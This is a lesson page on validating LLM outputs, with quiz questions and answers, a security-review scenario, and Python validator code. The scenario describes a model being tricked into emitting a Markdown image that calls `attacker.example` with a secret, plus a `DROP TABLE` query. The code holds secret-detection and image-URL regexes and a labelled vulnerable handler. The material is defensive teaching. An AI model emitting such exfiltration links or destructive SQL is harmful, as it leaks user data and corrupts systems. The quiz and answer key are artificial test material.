---
slug: output-validation
number: 287
title: Output Validation
track: ai-security
summary: >-
  Verifying model responses for schema compliance, policy safety, and leaked
  secrets before return.
prerequisites:
  - structured-outputs
related:
  - input-guardrails
  - content-moderation
  - pii-redaction
  - prompt-injection
quiz:
  beginner:
    - question: >-
        Why should you validate LLM outputs even if you already have input
        guardrails?
      options:
        - >-
          Input guardrails cannot predict everything the model might generate,
          hallucinate, or leak
        - Output validation makes the LLM train faster
        - Output validation eliminates the need for TLS
        - Models only leak secrets when input guardrails are enabled
      answer: 0
      explanation: >-
        Even harmless-looking inputs can cause a model to produce malformed
        JSON, echo sensitive context, or emit unsafe links; output validation is
        the last line of defense before the user or downstream code sees it.
    - question: >-
        Which risk is prevented by validating that an LLM's JSON output matches
        a strict Pydantic or JSON Schema?
      options:
        - GPU overheating
        - >-
          Unexpected fields, wrong types, or missing keys breaking downstream
          parsers and databases
        - DNS cache poisoning
        - BGP route hijacking
      answer: 1
      explanation: >-
        Schema validation guarantees that downstream code receives exact types,
        allowed enum values, and bounded string lengths rather than arbitrary
        model text.
    - question: >-
        What should happen if an output validator detects a leaked API key or
        disallowed URL in the model's response?
      options:
        - Return it anyway with a warning header
        - Retry with temperature set to 2.0
        - Redact or block the response and return a safe fallback message
        - Log the full API key in plain text to public metrics
      answer: 2
      explanation: >-
        Sensitive secrets or disallowed links must never reach the client;
        blocking or redacting the response prevents leakage.
  intermediate:
    - question: >-
        What is a key security risk when rendering LLM-generated Markdown or
        HTML directly in a browser without output sanitization?
      options:
        - Increased JPEG compression artifacts
        - Slow CSS grid layout calculation
        - Automatic WebSocket reconnection
        - >-
          Cross-site scripting (XSS) or data exfiltration via injected scripts
          and external image URLs
      answer: 3
      explanation: >-
        If a model outputs raw HTML or unvalidated Markdown links/images,
        rendering them unsanitized can execute scripts (XSS) or leak context via
        external image requests.
    - question: >-
        How do you validate streaming LLM responses without breaking
        token-by-token delivery completely?
      options:
        - >-
          Use a rolling lookahead buffer to scan chunks and run a final check
          before committing side effects
        - Disable all validation for streaming endpoints
        - Send every token twice
        - Only validate responses shorter than 10 characters
      answer: 0
      explanation: >-
        Buffering a small window (or validating complete sentences/chunks) lets
        streaming stay responsive while catching banned patterns, secrets, or
        malformed tags before display.
    - question: 'When an output fails schema validation, what is a safe recovery pattern?'
      options:
        - Execute the unvalidated string with eval()
        - >-
          Perform a bounded repair/retry with the validation error, then fall
          back to a safe deterministic error
        - Return the raw stack trace to the end user
        - Disable schema validation permanently
      answer: 1
      explanation: >-
        A bounded retry (1–2 attempts) feeding back the schema error often
        recovers formatting glitches, while a deterministic fallback ensures
        broken outputs never pass through.
scenario:
  prompt: >
    Your AI coding assistant returns Markdown answers that your React frontend

    renders. During a security review, a tester tricks the model into

    outputting an external Markdown image
    `![x](https://attacker.example/log?q=SECRET)`

    and an unverified SQL query containing a `DROP TABLE` statement that another

    service was supposed to parse.


    What output validation controls should you add on the backend and frontend?
  hints:
    - >-
      Distinguish between display safety (Markdown/HTML) and execution safety
      (structured schemas/SQL).
    - Consider what happens to secret patterns and URL allowlists.
  answer: |
    1. **Schema and action validation:** Require structured JSON output for any
       actionable query, enforce read-only SQL allowlists/AST checks (or
       parameterized templates), and reject DDL/DML like `DROP TABLE`.
    2. **Secret and PII scanning:** Scan generated text for secret prefixes
       (`sk-`, `AKIA`, JWTs) and PII patterns before returning to the client.
    3. **URL and Markdown sanitization:** Strip or block external image embeds
       and non-allowlisted links on the backend, and use a strict Markdown
       renderer (no raw HTML) on the frontend.
    4. **Safe fallback:** On validation failure, return a generic safe message
       and log the blocked output internally (with secrets masked) for analysis.
---

## Beginner

**Output validation** is the practice of inspecting and verifying an LLM's response *after* generation and *before* returning it to a user or passing it to downstream code. It checks that the response obeys structural schemas, contains no leaked secrets or PII, and stays within content and formatting policies.

**Analogy:** Even after hiring a great writer, a newspaper runs every article through a copy editor and legal check before printing. The writer creates the draft; the editor ensures no private phone numbers, broken formatting, or libelous claims go to print.

```mermaid
flowchart TD
  LLM["LLM Response"] --> Secret["Secret / PII Scanner"]
  Secret -- "Leak Found" --> Block["Block + Safe Fallback"]
  Secret -- "Clean" --> Schema["Schema / Policy Check"]
  Schema -- "Invalid" --> Retry{"Retries Left?"}
  Retry -- "Yes" --> Repair["Repair Prompt (Max 1-2)"]
  Repair --> LLM
  Retry -- "No" --> Block
  Schema -- "Valid" --> Sanitize["Sanitize Markdown / URLs"]
  Sanitize --> Return["Deliver to Client"]
```

### When output validation is essential
- **Structured integrations:** Anytime model output feeds a database query, API call, or UI component.
- **Web and Markdown UIs:** Preventing cross-site scripting (XSS) or data-exfiltration image URLs.
- **High-compliance domains:** Ensuring answers include required disclaimers or avoid prohibited claims.

### When to block vs. repair
- **Repair:** Minor JSON syntax or missing-field formatting errors (bounded to 1–2 retries).
- **Block immediately:** Leaked secrets, policy violations, or disallowed actions.

## Intermediate

Output validation is more reliable than input filtering for many risks because the model's response is already decoded into plain text or structured JSON. However, validating outputs introduces latency and streaming design choices.

### Trade-offs and failure modes
- **Streaming vs. full-response checks:** Checking a complete response is simple, but waiting for the last token hurts Time to First Token (TTFT) on long answers. A rolling chunk buffer balances responsiveness and safety, though cross-chunk patterns (like a secret split across two chunks) require overlap.
- **Repair loops and cost:** Retrying failed JSON validations improves reliability, but unbounded retries multiply latency and token spend.
- **Semantic vs. syntactic checks:** Schema validation catches wrong types and missing keys, but only a semantic check (regex, classifier, or grounding check) catches leaked context or unsafe URLs.

### Tunable knobs

| Knob | Typical range | Purpose |
| --- | --- | --- |
| Schema repair retries | `1–2` attempts | Recovers formatting glitches without runaway latency |
| Streaming lookahead overlap | `32–128` chars | Catches secrets or banned URLs split across chunk boundaries |
| Allowed URL domains | Explicit allowlist | Prevents data exfiltration via rendered links/images |
| Max output size | `1,000–4,000` tokens | Bounds memory, rendering, and downstream parser cost |

### Common mistakes
- **Rendering raw HTML from LLMs:** Always render plain text or sanitized Markdown with raw HTML disabled.
- **Trusting `JSON.parse` alone:** Valid JSON can still contain unexpected extra keys, negative numbers, or path-traversal strings—validate against a strict schema.
- **Logging raw blocked outputs:** If an output was blocked because it leaked a secret, mask the secret before writing the audit log.

## Worked Example

Below is a vulnerable handler that parses raw model JSON and returns unverified Markdown, compared with a defensive validator using Pydantic, secret scanning, and Markdown image/URL filtering.

```python
# VULNERABLE: trusts raw JSON and allows arbitrary Markdown image URLs
import json

def process_output_vulnerable(raw_text: str) -> dict:
    # Crash on bad JSON, no type bounds, no URL or secret checks
    return json.loads(raw_text)


# DEFENSIVE: strict Pydantic schema + secret & external image check
import re
from pydantic import BaseModel, Field

SECRET_RE = re.compile(r"(sk-[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16})")
MD_IMAGE_RE = re.compile(r"!\[[^\]]*\]\((https?://[^)]+)\)")

class SupportReply(BaseModel):
    answer: str = Field(min_length=1, max_length=2000)
    confidence: float = Field(ge=0.0, le=1.0)

def validate_output_secure(raw_json: str) -> SupportReply:
    reply = SupportReply.model_validate_json(raw_json)

    if SECRET_RE.search(reply.answer):
        raise ValueError("Blocked: potential secret detected in output")

    # Strip external Markdown images to prevent URL-based data exfiltration
    cleaned_answer = MD_IMAGE_RE.sub("[image removed]", reply.answer)
    return SupportReply(answer=cleaned_answer, confidence=reply.confidence)
```
